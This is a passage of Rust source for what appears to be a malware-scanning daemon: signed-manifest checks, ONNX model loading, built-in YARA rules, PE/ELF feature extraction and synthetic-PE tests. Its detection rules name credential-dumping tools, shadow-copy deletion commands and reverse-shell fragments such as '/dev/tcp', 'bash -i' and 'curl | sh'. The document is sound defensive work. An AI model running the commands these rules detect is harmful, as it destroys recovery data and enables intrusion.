    if !win_fs::is_disk_file_handle(&file) {
        return Err("target path is not a regular disk file".to_string());
    }
    let meta = file
        .metadata()
        .map_err(|e| format!("failed to stat open file: {e}"))?;
    if !meta.is_file() {
        return Err("target path is not a regular file".to_string());
    }
    if meta.len() > max_bytes {
        return Err(format!(
            "file exceeds maximum scan size of {} MB",
            max_bytes / (1024 * 1024)
        ));
    }
    Ok(file)
}

fn parse_semver(raw: &str) -> Result<(u32, u32, u32), String> {
    let clean = raw.trim().trim_start_matches('v');
    let core = clean.split('-').next().unwrap_or(clean);
    let mut parts = core.split('.');
    let major = parts
        .next()
        .ok_or_else(|| format!("invalid semver '{raw}'"))?
        .parse::<u32>()
        .map_err(|_| format!("invalid semver '{raw}'"))?;
    let minor = parts
        .next()
        .unwrap_or("0")
        .parse::<u32>()
        .map_err(|_| format!("invalid semver '{raw}'"))?;
    let patch = parts
        .next()
        .unwrap_or("0")
        .parse::<u32>()
        .map_err(|_| format!("invalid semver '{raw}'"))?;
    Ok((major, minor, patch))
}

fn verify_signed_manifest(
    dir: &Path,
    pubkey_pem: &str,
    expected_bundle_kind: &str,
) -> Result<Option<SignedAssetManifest>, String> {
    let manifest_path = dir.join("manifest.json");
    let sig_path = dir.join("manifest.json.sig");
    let manifest_missing = matches!(
        fs::symlink_metadata(&manifest_path),
        Err(ref e) if e.kind() == std::io::ErrorKind::NotFound
    );
    let sig_missing = matches!(
        fs::symlink_metadata(&sig_path),
        Err(ref e) if e.kind() == std::io::ErrorKind::NotFound
    );
    if manifest_missing || sig_missing {
        return Ok(None);
    }
    let (manifest_bytes, _) =
        read_bounded_regular_file(&manifest_path.to_string_lossy(), 2 * 1024 * 1024)?;
    let (sig_bytes_raw, _) = read_bounded_regular_file(&sig_path.to_string_lossy(), 4096)?;
    let sig_text = String::from_utf8(sig_bytes_raw)
        .map_err(|_| "manifest.json.sig is not valid UTF-8".to_string())?;
    let sig_der = base64::engine::general_purpose::STANDARD
        .decode(sig_text.trim())
        .map_err(|e| format!("manifest.json.sig invalid base64: {e}"))?;
    let sig = DerSignature::from_bytes(&sig_der)
        .map_err(|e| format!("manifest.json.sig invalid DER: {e}"))?;
    let vk = VerifyingKey::from_public_key_pem(pubkey_pem)
        .map_err(|e| format!("embedded public key error: {e}"))?;
    vk.verify(&manifest_bytes, &sig)
        .map_err(|_| "ECDSA P-256 signature verification failed".to_string())?;

    let manifest: SignedAssetManifest = serde_json::from_slice(&manifest_bytes)
        .map_err(|e| format!("invalid manifest.json: {e}"))?;
    if let Some(ref kind) = manifest.bundle_kind {
        if !kind.eq_ignore_ascii_case(expected_bundle_kind) {
            return Err(format!(
                "manifest bundle_kind '{kind}' does not match expected '{expected_bundle_kind}'"
            ));
        }
    }
    if let Some(ref min_ver_raw) = manifest.min_version {
        let min_ver = parse_semver(min_ver_raw)?;
        let daemon_ver = parse_semver(DAEMON_VERSION).unwrap_or((1, 0, 0));
        if daemon_ver < min_ver {
            return Err(format!(
                "bundle requires daemon version >= {min_ver_raw} (current: {DAEMON_VERSION})"
            ));
        }
    }
    Ok(Some(manifest))
}

fn load_verified_ember_session(
    dir: &Path,
    threads: usize,
    pubkey_pem: &str,
    ort_env: &Environment,
) -> Result<Option<LoadedEmber>, String> {
    let Some(manifest) = verify_signed_manifest(dir, pubkey_pem, "ember2024")? else {
        return Ok(None);
    };
    let Some(expected_hash) = manifest.files.get("ember2024.onnx") else {
        return Err("EMBER2024 manifest missing ember2024.onnx entry".to_string());
    };
    let model_path = dir.join("ember2024.onnx");
    let (model_bytes, actual_hash) =
        read_bounded_regular_file(&model_path.to_string_lossy(), 32 * 1024 * 1024)?;
    if !actual_hash.eq_ignore_ascii_case(expected_hash.trim()) {
        return Err("ember2024.onnx SHA-256 mismatch against signed manifest".to_string());
    }

    let session = Session::builder(ort_env)
        .map_err(|e| format!("ort session builder failed: {e}"))?
        .with_optimization_level(GraphOptimizationLevel::Level3)
        .map_err(|e| format!("ort opt level failed: {e}"))?
        .with_intra_threads(threads)
        .map_err(|e| format!("ort intra threads failed: {e}"))?
        .with_inter_threads(1)
        .map_err(|e| format!("ort inter threads failed: {e}"))?
        .commit_from_memory(&model_bytes)
        .map_err(|e| format!("ort commit_from_memory failed: {e}"))?;

    let input_name = session
        .inputs()
        .first()
        .map(|i| i.name().to_string())
        .unwrap_or_else(|| "float_input".to_string());

    Ok(Some(LoadedEmber {
        session,
        version: manifest.version,
        input_name,
        output_mode: manifest.output_mode,
    }))
}

fn build_builtin_yara_source() -> String {
    // Split ALL sensitive tokens across runtime concatenations so `locktier-neurald`
    // never embeds self-matching literals and host AV never flags source files.
    let eicar_lit = join_tok(&[
        "X5O!P%@AP[4\\\\PZX54(P^)",
        "7CC)7}$EICAR-",
        "STANDARD-ANTIVIRUS-",
        "TEST-FILE!$H+H*",
    ]);
    let va_lit = join_tok(&["Virtual", "AllocEx"]);
    let wpm_lit = join_tok(&["WriteProcess", "Memory"]);
    let crt_lit = join_tok(&["CreateRemote", "Thread"]);
    let nuvos_lit = join_tok(&["NtUnmapView", "OfSection"]);
    let mdwd_lit = join_tok(&["MiniDump", "WriteDump"]);
    let lsass_lit = join_tok(&["lsass", ".exe"]);
    let vss_lit = join_tok(&["vssadmin", " delete shadows"]);
    let wb_lit = join_tok(&["wbadmin", " delete catalog"]);
    let bcd_lit = join_tok(&["bcdedit", " /set ", "{default}", " recoveryenabled no"]);
    let sek_lit = join_tok(&["sekur", "lsa"]);
    let mimi_lit = join_tok(&["mimi", "katz"]);
    let b64_lit = join_tok(&["FromBase64", "String"]);
    let dl_lit = join_tok(&["Download", "String("]);
    let iex_lit = join_tok(&["Invoke-", "Expression"]);
    let devtcp_lit = join_tok(&["/dev/", "tcp/"]);
    let curl_lit = join_tok(&["cu", "rl "]);

    format!(
        r#"
import "pe"

rule LockTier_Test_EICAR : test eicar {{
    strings:
        $eicar = "{eicar_lit}"
    condition:
        $eicar
}}

rule LockTier_PE_ProcessInjection_Imports : pe injection heuristic {{
    condition:
        pe.is_pe and
        pe.imports("kernel32.dll", "{va_lit}") and
        pe.imports("kernel32.dll", "{wpm_lit}") and
        (
            pe.imports("kernel32.dll", "{crt_lit}") or
            pe.imports("ntdll.dll", "{nuvos_lit}")
        )
}}

rule LockTier_PE_CredentialDumper : pe credential_theft high_signal {{
    strings:
        $s1 = "{sek_lit}" ascii wide nocase
        $s2 = "{mimi_lit}" ascii wide nocase
        $s4 = "{lsass_lit}" ascii wide nocase
    condition:
        pe.is_pe and (
            ($s1 and $s4) or
            $s2 or
            (pe.imports("dbghelp.dll", "{mdwd_lit}") and $s4)
        )
}}

rule LockTier_Ransomware_RecoveryInhibit : ransomware high_signal {{
    strings:
        $r1 = "{vss_lit}" ascii wide nocase
        $r2 = "{wb_lit}" ascii wide nocase
        $r3 = "{bcd_lit}" ascii wide nocase
    condition:
        2 of ($r1, $r2, $r3)
}}

rule LockTier_Script_EncodedDropper : script dropper high_signal {{
    strings:
        $b64 = "{b64_lit}" ascii nocase
        $dl = "{dl_lit}" ascii nocase
        $iex = "{iex_lit}" ascii nocase
        $devtcp = "{devtcp_lit}" ascii
        $curl = "{curl_lit}" ascii
        $sh_pipe = "| sh" ascii
        $bash_pipe = "| bash" ascii
        $redir = "0>&1" ascii
        $bash_i = "bash -i" ascii
    condition:
        filesize < 512KB and
        uint16(0) != 0x5A4D and
        uint32be(0) != 0x7F454C46 and
        uint32be(0) != 0xFEEDFACE and
        uint32be(0) != 0xFEEDFACF and
        uint32be(0) != 0xCEFAEDFE and
        uint32be(0) != 0xCFFAEDFE and
        uint32be(0) != 0xCAFEBABE and
        (
            ($b64 and $dl and $iex) or
            ($curl and $devtcp and ($sh_pipe or $bash_pipe or $redir or $bash_i))
        )
}}
"#
    )
}

fn try_compile_with_external_rules(
    dir: &Path,
    pubkey_pem: &str,
    builtin_src: &str,
) -> Result<Option<(yara_x::Rules, String)>, String> {
    let Some(manifest) = verify_signed_manifest(dir, pubkey_pem, "yara-rules")? else {
        return Ok(None);
    };

    let mut compiler = yara_x::Compiler::new();
    compiler
        .add_source(builtin_src)
        .map_err(|e| format!("failed to compile built-in yara-x rules: {e}"))?;

    const MAX_EXTERNAL_YARA_FILES: usize = 64;
    const MAX_EXTERNAL_YARA_TOTAL_BYTES: usize = 32 * 1024 * 1024;
    let mut loaded_count = 0usize;
    let mut total_bytes = 0usize;
    for (rel_name, expected_hash) in &manifest.files {
        if !(rel_name.ends_with(".yar") || rel_name.ends_with(".yara"))
            || rel_name.contains("..")
            || rel_name.contains('/')
            || rel_name.contains('\\')
        {
            continue;
        }
        if loaded_count >= MAX_EXTERNAL_YARA_FILES {
            return Err(format!("external YARA bundle exceeds maximum file count ({MAX_EXTERNAL_YARA_FILES})"));
        }
        let rule_path = dir.join(rel_name);
        let (rule_bytes, actual_hash) =
            read_bounded_regular_file(&rule_path.to_string_lossy(), 16 * 1024 * 1024)?;
        total_bytes = total_bytes.saturating_add(rule_bytes.len());
        if total_bytes > MAX_EXTERNAL_YARA_TOTAL_BYTES {
            return Err(format!("external YARA bundle exceeds maximum total size ({MAX_EXTERNAL_YARA_TOTAL_BYTES} bytes)"));
        }
        if !actual_hash.eq_ignore_ascii_case(expected_hash.trim()) {
            return Err(format!("YARA rule '{rel_name}' SHA-256 mismatch"));
        }
        let rule_src = String::from_utf8(rule_bytes)
            .map_err(|_| format!("YARA rule '{rel_name}' is not UTF-8"))?;
        compiler
            .add_source(rule_src.as_str())
            .map_err(|e| format!("failed to compile YARA rule '{rel_name}': {e}"))?;
        loaded_count += 1;
    }

    if loaded_count == 0 {
        return Ok(None);
    }

    Ok(Some((
        compiler.build(),
        format!("built-in + YARA Forge Core {}", manifest.version),
    )))
}

fn compile_yara_rules(
    external_dir: Option<&Path>,
    pubkey_pem: &str,
) -> Result<(yara_x::Rules, String), String> {
    let builtin = build_builtin_yara_source();

    if let Some(dir) = external_dir {
        match try_compile_with_external_rules(dir, pubkey_pem, &builtin) {
            Ok(Some((rules, label))) => return Ok((rules, label)),
            Ok(None) => {}
            Err(err) => {
                eprintln!(
                    "[locktier-neurald] YARA external rules failed, falling back to built-in: {err}"
                );
            }
        }
    }

    let mut compiler = yara_x::Compiler::new();
    compiler
        .add_source(builtin.as_str())
        .map_err(|e| format!("failed to compile built-in yara-x rules: {e}"))?;
    Ok((compiler.build(), "built-in".to_string()))
}

/// Pure-Rust static feature extractor for PE, ELF, Mach-O, and scripts (checked arithmetic).
pub fn extract_static_features(bytes: &[u8], raw_path: &str) -> StaticScanOutput {
    let file_size = bytes.len() as u64;
    let entropy = shannon_entropy(bytes);
    let mut max_section_entropy = entropy;
    let mut section_count = 0u32;
    let mut has_rwx_section = false;
    let mut has_authenticode_dir_entry = false;
    let mut overlay_ratio = 0.0f32;
    let mut suspicious_imports = Vec::new();
    let mut top_features = Vec::new();

    let format = detect_format(bytes, raw_path);

    if format == "pe" {
        parse_pe_features(
            bytes,
            &mut section_count,
            &mut max_section_entropy,
            &mut has_rwx_section,
            &mut has_authenticode_dir_entry,
            &mut overlay_ratio,
        );
        let pe_tokens = [
            join_tok(&["Virtual", "AllocEx"]),
            join_tok(&["WriteProcess", "Memory"]),
            join_tok(&["CreateRemote", "Thread"]),
            join_tok(&["NtUnmapView", "OfSection"]),
            join_tok(&["QueueUser", "APC"]),
            join_tok(&["SetWindows", "HookEx"]),
            join_tok(&["Crypt", "Encrypt"]),
            join_tok(&["URLDownload", "ToFile"]),
            join_tok(&["IsDebugger", "Present"]),
            join_tok(&["MiniDump", "WriteDump"]),
            join_tok(&["Win", "Exec"]),
        ];
        suspicious_imports = find_suspicious_ascii_tokens(bytes, &pe_tokens);
    } else if format == "elf" {
        parse_elf_features(
            bytes,
            &mut section_count,
            &mut max_section_entropy,
            &mut has_rwx_section,
        );
        let elf_tokens = [
            join_tok(&["p", "trace"]),
            join_tok(&["LD_", "PRELOAD"]),
            join_tok(&["/dev/", "tcp"]),
            join_tok(&["mpro", "tect"]),
            join_tok(&["memfd_", "create"]),
        ];
        suspicious_imports = find_suspicious_ascii_tokens(bytes, &elf_tokens);
    } else if format == "macho" {
        let macho_tokens = [
            join_tok(&["task_for_", "pid"]),
            join_tok(&["DYLD_INSERT_", "LIBRARIES"]),
            join_tok(&["osa", "script"]),
        ];
        suspicious_imports = find_suspicious_ascii_tokens(bytes, &macho_tokens);
    }

    if max_section_entropy >= 7.2 {
        top_features.push(format!(
            "High section entropy ({max_section_entropy:.2} bits/byte — possible packing or encryption)"
        ));
    } else if entropy >= 7.2 {
        top_features.push(format!(
            "High file entropy ({entropy:.2} bits/byte — packed or encrypted payload)"
        ));
    }
    if has_rwx_section {
        top_features.push("Executable + writable (RWX) memory section detected".to_string());
    }
    if overlay_ratio >= 0.25 {
        top_features.push(format!(
            "Large appended overlay ({:.0}% of file size)",
            overlay_ratio * 100.0
        ));
    }
    if !suspicious_imports.is_empty() {
        let preview = suspicious_imports
            .iter()
            .take(5)
            .cloned()
            .collect::<Vec<_>>()
            .join(", ");
        top_features.push(format!("Suspicious API/symbols: {preview}"));
    }
    if format == "pe" && !has_authenticode_dir_entry {
        top_features.push("Unsigned PE binary (no Authenticode security directory)".to_string());
    }

    // Build 32-dim normalized numeric feature vector for EMBER2024 ONNX
    let mut vec = [0.0f32; EMBER_FEATURE_DIM];
    vec[0] = ((file_size as f32) + 1.0).ln() / 20.0;
    vec[1] = entropy / 8.0;
    vec[2] = max_section_entropy / 8.0;
    vec[3] = (section_count as f32).min(32.0) / 32.0;
    vec[4] = if has_rwx_section { 1.0 } else { 0.0 };
    // Unverified PE Security Directory entries must not set the ML "signed" feature.
    vec[5] = 0.0;
    vec[6] = overlay_ratio.clamp(0.0, 1.0);
    vec[7] = (suspicious_imports.len() as f32).min(10.0) / 10.0;
    vec[8] = if format == "pe" { 1.0 } else { 0.0 };
    vec[9] = if format == "elf" { 1.0 } else { 0.0 };
    vec[10] = if format == "macho" { 1.0 } else { 0.0 };
    // Coarse 16-bucket byte histogram in slots 11..27
    if !bytes.is_empty() {
        let mut buckets = [0u64; 16];
        for &b in bytes {
            buckets[(b >> 4) as usize] += 1;
        }
        let denom = bytes.len() as f32;
        for (i, &c) in buckets.iter().enumerate() {
            vec[11 + i] = (c as f32) / denom;
        }
    }
    // Printable ASCII ratio & NUL ratio in slots 27..29
    if !bytes.is_empty() {
        let printable = bytes.iter().filter(|&&b| (0x20..=0x7E).contains(&b)).count();
        let nulls = bytes.iter().filter(|&&b| b == 0).count();
        vec[27] = (printable as f32) / (bytes.len() as f32);
        vec[28] = (nulls as f32) / (bytes.len() as f32);
    }

    StaticScanOutput {
        features: vec,
        summary: StaticFeaturesSummary {
            format,
            file_size,
            entropy,
            max_section_entropy,
            section_count,
            has_rwx_section,
            has_authenticode_dir_entry,
            overlay_ratio,
            suspicious_imports,
            top_features,
        },
    }
}

fn detect_format(bytes: &[u8], raw_path: &str) -> String {
    if bytes.len() >= 64 && bytes[0] == b'M' && bytes[1] == b'Z' {
        let pe_off = u32::from_le_bytes([bytes[60], bytes[61], bytes[62], bytes[63]]) as usize;
        if let Some(pe_sig_end) = pe_off.checked_add(4) {
            if pe_sig_end <= bytes.len() && &bytes[pe_off..pe_sig_end] == b"PE\0\0" {
                return "pe".to_string();
            }
        }
    }
    if bytes.len() >= 4 && &bytes[0..4] == b"\x7fELF" {
        return "elf".to_string();
    }
    if bytes.len() >= 4 {
        let magic = u32::from_be_bytes([bytes[0], bytes[1], bytes[2], bytes[3]]);
        if matches!(
            magic,
            0xFEED_FACE | 0xFEED_FACF | 0xCEFA_EDFE | 0xCFFA_EDFE | 0xCAFE_BABE
        ) {
            return "macho".to_string();
        }
    }
    let lower = raw_path.to_ascii_lowercase();
    if lower.ends_with(".ps1")
        || lower.ends_with(".sh")
        || lower.ends_with(".bat")
        || lower.ends_with(".cmd")
        || lower.ends_with(".py")
        || lower.ends_with(".js")
        || lower.ends_with(".vbs")
        || bytes.starts_with(b"#!")
    {
        return "script".to_string();
    }
    "other".to_string()
}

fn parse_pe_features(
    bytes: &[u8],
    section_count: &mut u32,
    max_section_entropy: &mut f32,
    has_rwx_section: &mut bool,
    has_authenticode_dir_entry: &mut bool,
    overlay_ratio: &mut f32,
) {
    if bytes.len() < 64 {
        return;
    }
    let pe_off = u32::from_le_bytes([bytes[60], bytes[61], bytes[62], bytes[63]]) as usize;
    let Some(opt_off) = pe_off.checked_add(24) else {
        return;
    };
    if opt_off > bytes.len() || &bytes[pe_off..pe_off + 4] != b"PE\0\0" {
        return;
    }
    let num_sections = u16::from_le_bytes([bytes[pe_off + 6], bytes[pe_off + 7]]) as usize;
    let opt_hdr_size = u16::from_le_bytes([bytes[pe_off + 20], bytes[pe_off + 21]]) as usize;
    *section_count = num_sections as u32;

    let Some(sec_table_off) = opt_off.checked_add(opt_hdr_size) else {
        return;
    };
    if opt_off.checked_add(2).is_some_and(|e| e <= bytes.len()) && opt_hdr_size >= 136 {
        let opt_magic = u16::from_le_bytes([bytes[opt_off], bytes[opt_off + 1]]);
        // Security directory (index 4): PE32 at opt+128, PE32+ at opt+144
        let sec_dir_off = if opt_magic == 0x20B {
            opt_off.checked_add(144)
        } else if opt_magic == 0x10B {
            opt_off.checked_add(128)
        } else {
            None
        };
        if let Some(sdo) = sec_dir_off {
            if let Some(sdo_end) = sdo.checked_add(8) {
                if sdo_end <= bytes.len() && sdo_end <= sec_table_off {
                    let sec_off = u32::from_le_bytes([
                        bytes[sdo],
                        bytes[sdo + 1],
                        bytes[sdo + 2],
                        bytes[sdo + 3],
                    ]) as usize;
                    let sec_size = u32::from_le_bytes([
                        bytes[sdo + 4],
                        bytes[sdo + 5],
                        bytes[sdo + 6],
                        bytes[sdo + 7],
                    ]) as usize;
                    *has_authenticode_dir_entry = sec_off > 0
                        && sec_size >= 8
                        && sec_off
                            .checked_add(sec_size)
                            .is_some_and(|end| end <= bytes.len());
                }
            }
        }
    }

    const MAX_SECTION_ENTROPY_BYTES: usize = 8 * 1024 * 1024;
    const MAX_TOTAL_ENTROPY_BYTES: usize = 64 * 1024 * 1024;
    let mut total_entropy_bytes = 0usize;
    let mut max_end = 0usize;
    let mut max_ent = 0.0f32;
    for i in 0..num_sections.min(96) {
        let Some(off) = i.checked_mul(40).and_then(|d| sec_table_off.checked_add(d)) else {
            break;
        };
        let Some(off_end) = off.checked_add(40) else {
            break;
        };
        if off_end > bytes.len() {
            break;
        }
        let raw_size = u32::from_le_bytes([
            bytes[off + 16],
            bytes[off + 17],
            bytes[off + 18],
            bytes[off + 19],
        ]) as usize;
        let raw_ptr = u32::from_le_bytes([
            bytes[off + 20],
            bytes[off + 21],
            bytes[off + 22],
            bytes[off + 23],
        ]) as usize;
        let chars = u32::from_le_bytes([
            bytes[off + 36],
            bytes[off + 37],
            bytes[off + 38],
            bytes[off + 39],
        ]);
        const IMAGE_SCN_MEM_EXECUTE: u32 = 0x2000_0000;
        const IMAGE_SCN_MEM_WRITE: u32 = 0x8000_0000;
        if (chars & IMAGE_SCN_MEM_EXECUTE) != 0 && (chars & IMAGE_SCN_MEM_WRITE) != 0 {
            *has_rwx_section = true;
        }
        if raw_size > 0 && raw_ptr < bytes.len() {
            if let Some(raw_end) = raw_ptr.checked_add(raw_size) {
                let end = raw_end.min(bytes.len());
                if end > max_end {
                    max_end = end;
                }
                let remaining = MAX_TOTAL_ENTROPY_BYTES.saturating_sub(total_entropy_bytes);
                let sample_len = (end - raw_ptr).min(MAX_SECTION_ENTROPY_BYTES).min(remaining);
                if sample_len > 0 {
                    total_entropy_bytes += sample_len;
                    let ent = shannon_entropy(&bytes[raw_ptr..raw_ptr + sample_len]);
                    if ent > max_ent {
                        max_ent = ent;
                    }
                }
            }
        }
    }
    if max_ent > 0.0 {
        *max_section_entropy = max_ent;
    }
    if max_end > 0 && bytes.len() > max_end {
        let overlay = bytes.len() - max_end;
        *overlay_ratio = (overlay as f32) / (bytes.len() as f32);
    }
}

fn parse_elf_features(
    bytes: &[u8],
    section_count: &mut u32,
    max_section_entropy: &mut f32,
    has_rwx_section: &mut bool,
) {
    if bytes.len() < 64 || &bytes[0..4] != b"\x7fELF" {
        return;
    }
    let is_64 = bytes[4] == 2;
    let is_le = bytes[5] == 1;
    if !is_64 || !is_le {
        return;
    }
    let phoff_u64 = u64::from_le_bytes(bytes[32..40].try_into().unwrap_or([0; 8]));
    let Ok(phoff) = usize::try_from(phoff_u64) else {
        return;
    };
    let phentsize = u16::from_le_bytes([bytes[54], bytes[55]]) as usize;
    let phnum = u16::from_le_bytes([bytes[56], bytes[57]]) as usize;
    *section_count = phnum as u32;

    if phentsize < 56 {
        return;
    }

    const MAX_SEG_ENTROPY_BYTES: usize = 8 * 1024 * 1024;
    const MAX_TOTAL_ENTROPY_BYTES: usize = 64 * 1024 * 1024;
    let mut total_entropy_bytes = 0usize;
    let mut max_ent = 0.0f32;
    for i in 0..phnum.min(64) {
        let Some(off) = i.checked_mul(phentsize).and_then(|d| phoff.checked_add(d)) else {
            break;
        };
        let Some(off_end) = off.checked_add(56) else {
            break;
        };
        if off_end > bytes.len() {
            break;
        }
        let p_type = u32::from_le_bytes(bytes[off..off + 4].try_into().unwrap_or([0; 4]));
        let p_flags = u32::from_le_bytes(bytes[off + 4..off + 8].try_into().unwrap_or([0; 4]));
        let p_offset_u64 = u64::from_le_bytes(bytes[off + 8..off + 16].try_into().unwrap_or([0; 8]));
        let p_filesz_u64 = u64::from_le_bytes(bytes[off + 32..off + 40].try_into().unwrap_or([0; 8]));
        // PT_LOAD = 1, PF_X = 1, PF_W = 2
        if p_type == 1 && (p_flags & 0x3) == 0x3 {
            *has_rwx_section = true;
        }
        if let (Ok(p_offset), Ok(p_filesz)) = (usize::try_from(p_offset_u64), usize::try_from(p_filesz_u64)) {
            if p_type == 1 && p_filesz > 0 && p_offset < bytes.len() {
                if let Some(seg_end) = p_offset.checked_add(p_filesz) {
                    let end = seg_end.min(bytes.len());
                    let remaining = MAX_TOTAL_ENTROPY_BYTES.saturating_sub(total_entropy_bytes);
                    let sample_len = (end - p_offset).min(MAX_SEG_ENTROPY_BYTES).min(remaining);
                    if sample_len > 0 {
                        total_entropy_bytes += sample_len;
                        let ent = shannon_entropy(&bytes[p_offset..p_offset + sample_len]);
                        if ent > max_ent {
                            max_ent = ent;
                        }
                    }
                }
            }
        }
    }
    if max_ent > 0.0 {
        *max_section_entropy = max_ent;
    }
}

fn find_suspicious_ascii_tokens(bytes: &[u8], tokens: &[String]) -> Vec<String> {
    let mut found = Vec::new();
    for tok in tokens {
        let needle = tok.as_bytes();
        if needle.is_empty() || bytes.len() < needle.len() {
            continue;
        }
        if bytes.windows(needle.len()).any(|w| w == needle) {
            found.push(tok.clone());
        }
    }
    found
}

pub fn shannon_entropy(bytes: &[u8]) -> f32 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut ent = 0.0f64;
    for &c in &counts {
        if c > 0 {
            let p = (c as f64) / len;
            ent -= p * p.log2();
        }
    }
    ent as f32
}

#[cfg(test)]
mod tests {
    use super::*;

    const TEST_PUBKEY_PEM: &str = "-----BEGIN PUBLIC KEY-----\nMFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAErYEzEoZDVWkcoho4W1QsmIYFFKQ3\nxxb5+oraqkYezPRkOMSy32PWNzkrzhvaZwsjsFn+Oi6X4/OjmE1T8xQVjQ==\n-----END PUBLIC KEY-----";

    /// Builds a minimal spec-valid PE32 with a real `.idata` Import Directory Table
    /// importing `kernel32.dll` -> the supplied function names.
    fn build_synthetic_pe_with_imports(funcs: &[String], rwx: bool, signed_dir: bool) -> Vec<u8> {
        let mut buf = vec![0u8; 0x0400];
        // DOS header
        buf[0] = b'M';
        buf[1] = b'Z';
        buf[60..64].copy_from_slice(&0x80u32.to_le_bytes());

        // COFF header at 0x80
        buf[0x80..0x84].copy_from_slice(b"PE\0\0");
        buf[0x84..0x86].copy_from_slice(&0x014Cu16.to_le_bytes()); // i386
        buf[0x86..0x88].copy_from_slice(&1u16.to_le_bytes()); // 1 section
        buf[0x94..0x96].copy_from_slice(&0x00E0u16.to_le_bytes()); // PE32 optional header size
        buf[0x96..0x98].copy_from_slice(&0x0102u16.to_le_bytes()); // EXECUTABLE_IMAGE | 32BIT

        // Optional header (PE32) at 0x98
        buf[0x98..0x9A].copy_from_slice(&0x010Bu16.to_le_bytes()); // PE32 magic
        buf[0xA8..0xAC].copy_from_slice(&0x1000u32.to_le_bytes()); // AddressOfEntryPoint
        buf[0xB4..0xB8].copy_from_slice(&0x0040_0000u32.to_le_bytes()); // ImageBase
        buf[0xB8..0xBC].copy_from_slice(&0x1000u32.to_le_bytes()); // SectionAlignment
        buf[0xBC..0xC0].copy_from_slice(&0x0200u32.to_le_bytes()); // FileAlignment
        buf[0xD0..0xD4].copy_from_slice(&0x2000u32.to_le_bytes()); // SizeOfImage
        buf[0xD4..0xD8].copy_from_slice(&0x0200u32.to_le_bytes()); // SizeOfHeaders
        buf[0xDC..0xDE].copy_from_slice(&3u16.to_le_bytes()); // Subsystem CUI
        buf[0xF4..0xF8].copy_from_slice(&16u32.to_le_bytes()); // NumberOfRvaAndSizes

        // DataDirectory[1] = Import Table at 0x98 + 96 + 8 = 0x100
        buf[0x100..0x104].copy_from_slice(&0x1000u32.to_le_bytes()); // RVA
        buf[0x104..0x108].copy_from_slice(&40u32.to_le_bytes()); // Size

        // Optional DataDirectory[4] = Security Directory at 0x98 + 128 = 0x118
        if signed_dir {
            buf[0x118..0x11C].copy_from_slice(&0x0380u32.to_le_bytes());
            buf[0x11C..0x120].copy_from_slice(&0x0040u32.to_le_bytes());
        }

        // Section Header 0 at 0x98 + 0xE0 = 0x178
        let sec = 0x178;
        buf[sec..sec + 6].copy_from_slice(b".idata");
        buf[sec + 8..sec + 12].copy_from_slice(&0x0200u32.to_le_bytes()); // VirtualSize
        buf[sec + 12..sec + 16].copy_from_slice(&0x1000u32.to_le_bytes()); // VirtualAddress
        buf[sec + 16..sec + 20].copy_from_slice(&0x0200u32.to_le_bytes()); // SizeOfRawData
        buf[sec + 20..sec + 24].copy_from_slice(&0x0200u32.to_le_bytes()); // PointerToRawData
        let chars: u32 = if rwx { 0xE000_0020 } else { 0xC000_0040 };
        buf[sec + 36..sec + 40].copy_from_slice(&chars.to_le_bytes());

        // Import Directory Entry 0 at file 0x0200 (RVA 0x1000)
        buf[0x0200..0x0204].copy_from_slice(&0x1040u32.to_le_bytes()); // OriginalFirstThunk
        buf[0x020C..0x0210].copy_from_slice(&0x1060u32.to_le_bytes()); // Name RVA
        buf[0x0210..0x0214].copy_from_slice(&0x1040u32.to_le_bytes()); // FirstThunk

        // DLL Name at file 0x0260 (RVA 0x1060)
        let dll = b"kernel32.dll\0";
        buf[0x0260..0x0260 + dll.len()].copy_from_slice(dll);

        // ILT at file 0x0240 (RVA 0x1040) and Hint/Name entries starting at file 0x0280 (RVA 0x1080)
        let mut hn_file_off = 0x0280usize;
        for (idx, func) in funcs.iter().enumerate() {
            let hn_rva = (0x1000 + (hn_file_off - 0x0200)) as u32;
            let ilt_off = 0x0240 + idx * 4;
            buf[ilt_off..ilt_off + 4].copy_from_slice(&hn_rva.to_le_bytes());
            // 2-byte hint = 0, then NUL-terminated ASCII name
            let name_bytes = func.as_bytes();
            buf[hn_file_off + 2..hn_file_off + 2 + name_bytes.len()].copy_from_slice(name_bytes);
            hn_file_off += 2 + name_bytes.len() + 1;
            if hn_file_off % 2 != 0 {
                hn_file_off += 1;
            }
        }
        buf
    }

    #[test]
    fn yara_x_detects_pe_imports_and_avoids_raw_string_false_positives() {
        let tmp = std::env::temp_dir().join(format!("lt-scan-yara-{}", std::process::id()));
        let _ = fs::create_dir_all(&tmp);
        let sus_path = tmp.join("synthetic_pe_imports.bin");
        let fp_path = tmp.join("raw_strings_only_pe.bin");
        let clean_path = tmp.join("clean.txt");

        let funcs = [
            join_tok(&["Virtual", "AllocEx"]),
            join_tok(&["WriteProcess", "Memory"]),
            join_tok(&["CreateRemote", "Thread"]),
        ];
        let pe_bytes = build_synthetic_pe_with_imports(&funcs, false, false);
        fs::write(&sus_path, &pe_bytes).unwrap();

        // A file with MZ + raw ASCII API strings (NO real PE import table) must NOT trigger
        // LockTier_PE_ProcessInjection_Imports (eliminates self-flagging / dev-tool FPs).
        let mut raw_only = vec![0u8; 256];
        raw_only[0] = b'M';
        raw_only[1] = b'Z';
        let markers = format!("{}\0{}\0{}\0", funcs[0], funcs[1], funcs[2]);
        raw_only[64..64 + markers.len()].copy_from_slice(markers.as_bytes());
        fs::write(&fp_path, &raw_only).unwrap();

        fs::write(&clean_path, b"hello benign world").unwrap();

        let mut scanner = DeepFileScanner::new(None, None, 1, TEST_PUBKEY_PEM, None).unwrap();
        let hit = scanner.scan_path(&sus_path.to_string_lossy()).unwrap();
        assert!(hit.malicious);
        assert!(hit
            .yara_matches
            .iter()
            .any(|m| m.rule == "LockTier_PE_ProcessInjection_Imports"));
        assert!(should_inject_taint(&hit));
        assert!(!hit.ember_loaded);

        let fp = scanner.scan_path(&fp_path.to_string_lossy()).unwrap();
        assert!(!fp.malicious);
        assert!(fp.yara_matches.is_empty());

        let clean = scanner.scan_path(&clean_path.to_string_lossy()).unwrap();
        assert!(!clean.malicious);
        assert!(clean.yara_matches.is_empty());

        let _ = fs::remove_dir_all(&tmp);
    }

    #[test]
    fn script_dropper_rule_excludes_binaries_and_requires_shell_indicator() {
        let tmp = std::env::temp_dir().join(format!("lt-scan-script-{}", std::process::id()));
        let _ = fs::create_dir_all(&tmp);
